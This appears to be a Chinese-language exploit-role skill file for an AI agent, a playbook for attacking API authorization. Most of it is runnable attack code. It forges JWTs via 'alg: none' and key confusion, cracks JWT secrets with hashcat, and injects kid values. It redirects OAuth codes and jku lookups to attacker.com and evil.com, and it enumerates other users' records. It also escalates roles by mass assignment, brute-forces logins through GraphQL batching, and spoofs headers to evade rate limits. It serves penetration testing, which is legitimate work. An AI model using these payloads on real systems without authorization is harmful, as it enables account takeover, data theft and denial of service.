---
name: api-authz
description: API 授权测试：JWT 算法/密钥绕过、OAuth 重定向与 PKCE 降级、IDOR 越权、批量赋值、GraphQL 内省与批处理、限流绕过
whenToUse: 目标以 API 为主（REST/GraphQL/gRPC-Web），或拿到了 token 需要验证是不是"看着有权限实际没校验"
role: exploit
enabled: true
---

# API 授权测试

## 0 · 核心思路：授权不等于认证

**认证**（你是谁）通常做得好；**授权**（你能碰什么）经常漏。
所以拿到合法账号之后，主攻方向是**横向越权**（同角色看别人数据）和**纵向越权**（低权限调高权限接口）。

先把 API 面摸清：

```bash
# OpenAPI / Swagger 常常裸奔
curl -s "$BASE/swagger.json" | head -20
curl -s "$BASE/v3/api-docs"  | head -20
curl -s "$BASE/openapi.json" | head -20
# 前端 bundle 里找接口
curl -s "$BASE/static/js/app.js" | grep -oE '"/api/[a-zA-Z0-9/_-]+"' | sort -u | head -40
```

---

## 1 · JWT

### 1.1 先解码，看结构

```bash
TOKEN='eyJ...'
echo "$TOKEN" | cut -d. -f1 | base64 -d 2>/dev/null | jq .   # header
echo "$TOKEN" | cut -d. -f2 | base64 -d 2>/dev/null | jq .   # payload
```

重点看：`alg`、`kid`、`jku`、`x5u`、`role`/`scope`/`is_admin`。

### 1.2 `alg: none`

```python
import base64, json
def b64(d): return base64.urlsafe_b64encode(json.dumps(d).encode()).decode().rstrip('=')
h = b64({"alg":"none","typ":"JWT"})
p = b64({"sub":"admin","role":"admin","exp":9999999999})
print(f"{h}.{p}.")          # 注意末尾那个点，签名为空
```

**变体**：`None`、`NONE`、`nOnE` —— 有些库只小写比较。

### 1.3 密钥混淆（RS256 → HS256）

服务端用公钥验 RS256。如果它**按 header 里的 alg 选验证方式**，就把 alg 改成 HS256，用**公钥内容当 HMAC 密钥**签名：

```python
import jwt     # pip install pyjwt
pub = open('public.pem','rb').read()
print(jwt.encode({"sub":"admin","role":"admin"}, pub, algorithm="HS256"))
```

### 1.4 弱密钥爆破

```bash
# 先存一个有效 token，再爆破
hashcat -a 0 -m 16500 token.txt /usr/share/wordlists/rockyou.txt
# 或
john --format=HMAC-SHA256 token.txt --wordlist=rockyou.txt
```

命中之后就能任意签发。

### 1.5 `kid` 注入

`kid` 常被拼进文件路径或 SQL：

```
{"alg":"HS256","kid":"../../../../dev/null"}      → 空密钥签名
{"alg":"HS256","kid":"key1' UNION SELECT 'secret'-- -"}
```

### 1.6 `jku` / `x5u` 指向自己的服务器

```json
{"alg":"RS256","jku":"https://attacker.com/jwks.json"}
```

前提是服务端真的会去拉 `jku` 且不校验域名白名单。**测法**：改 `jku` 指向自己的 HTTPS，看服务端有没有请求进来（看自己服务器日志）。

---

## 2 · OAuth / OIDC

### 2.1 `redirect_uri` 绕过

```
# 严格匹配失效的常见形态
redirect_uri=https://app.com.evil.com/cb
redirect_uri=https://app.com@evil.com/cb
redirect_uri=https://app.com/cb/../../evil
redirect_uri=https://app.com/cb?next=https://evil.com
redirect_uri=https://app.com/cb#@evil.com
```

**判据**：code 被送到你的域名 → 拿到 code 换 token 成功。

### 2.2 `state` 缺失 → CSRF 绑定账号

登录流程里没有 `state`，就能构造一个链接让受害者用**攻击者的** code 完成绑定，之后攻击者能看到受害者的数据。

### 2.3 PKCE 降级

如果服务端对 public client 才强制 PKCE，把 client 类型改成 confidential（或干脆不传 `code_challenge`）看是否被接受。

### 2.4 scope 提升

```bash
# 申请时加 scope
scope=read+write+admin
# 或在 token 里已有 scope 后面追加
```

---

## 3 · IDOR（越权访问对象）

最容易被忽略、收益最大。做法是**穷举 ID 的变化维度**：

```bash
# 1) 顺序 ID
for i in $(seq 1000 1010); do
  curl -s -H "Authorization: Bearer $TOKEN" "$BASE/api/user/$i" -o /tmp/u$i.json
done
ls -la /tmp/u*.json        # 有别人数据 = IDOR

# 2) UUID 也别放弃：从列表接口拿别人的 UUID
curl -s -H "Authorization: Bearer $TOKEN" "$BASE/api/users?limit=100" | jq -r '.items[].id'

# 3) 换方法绕过
curl -X PUT  ... /api/user/1001
curl -X PATCH ... /api/user/1001
curl -X DELETE ... /api/user/1001

# 4) 换字段名绕过
/api/user/1001  →  /api/user/1001?userId=me
```

**关键测试**：用**A 账号的 token** 访问 **B 账号的资源**。同一个 token 访问自己的资源永远是 200，没有信息量。

---

## 4 · 批量赋值（Mass Assignment）

接口回显里有 `role`、`is_admin`、`balance` 这类字段，就试着在更新请求里带上：

```bash
curl -X PATCH "$BASE/api/profile" -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' \
  -d '{"nickname":"x","role":"admin","is_admin":true,"balance":99999}'
```

**判据**：再查一次自己的信息，字段真的变了。只是"没报错"不算。

---

## 5 · GraphQL

```bash
# 内省（很多环境没关）
curl -s -X POST "$BASE/graphql" -H 'Content-Type: application/json' \
  -d '{"query":"{__schema{types{name fields{name}}}}"}' | jq -r '.data.__schema.types[].name' | head -30

# 找敏感 mutation
curl -s -X POST "$BASE/graphql" -H 'Content-Type: application/json' \
  -d '{"query":"{__schema{mutationType{fields{name args{name}}}}}"}' | jq .

# 单请求批量（绕过限流）
curl -s -X POST "$BASE/graphql" -H 'Content-Type: application/json' \
  -d '[{"query":"mutation{login(u:\"a\",p:\"1\"){token}}"},{"query":"mutation{login(u:\"a\",p:\"2\"){token}}"}]'

# 别名批量（更隐蔽）
curl -s -X POST "$BASE/graphql" -H 'Content-Type: application/json' \
  -d '{"query":"mutation{a:login(u:\"a\",p:\"1\"){token} b:login(u:\"a\",p:\"2\"){token}}"}'
```

**深度攻击**：嵌套查询把服务打挂（`user{friends{friends{friends{...}}}}`）。

---

## 6 · 限流与枚举

```bash
# 限流是按 IP 还是按账号？
for i in $(seq 1 30); do curl -s -o /dev/null -w "%{http_code} " "$BASE/api/login" -d 'u=a&p=x'; done; echo

# 常见绕过：改 header
X-Forwarded-For: 1.1.1.1
X-Real-IP: 1.1.1.1
# 大小写变换绕过路径规则
/api/login  →  /API/login  →  /api//login  →  /api/login/
```

**用户枚举**：注册/找回密码接口的响应差异（"用户不存在" vs "已发送"）或**时间差**（存在的用户会走密码哈希，慢几十毫秒）。

---

## 7 · 交付判据

| 结论 | 证据 |
|---|---|
| 越权成立 | A 的 token 拿到了 B 的数据（贴出两条不同用户的数据对比） |
| JWT 可伪造 | 伪造的 token 能访问需要认证的接口并返回 200 + 数据 |
| 枚举成立 | 存在/不存在的响应差异稳定复现 ≥10 次 |

**只证明"接口返回 200"不算越权**——很多接口对无权请求也返回 200 + 空数据。

## 铁律

- **必须有第二个账号**。没有 B 账号就没法测横向越权，这是前置条件。
- **改完要重新查**：`PATCH` 返回 200 只说明请求被接受，字段有没有真改要再 `GET` 一次。
- **JWT 改完先看服务端有没有拒绝**，再谈利用；`alg:none` 在多数现代库上已经不成立。
- **别把"能爆破"当结论**，要给出命中后的实际影响。
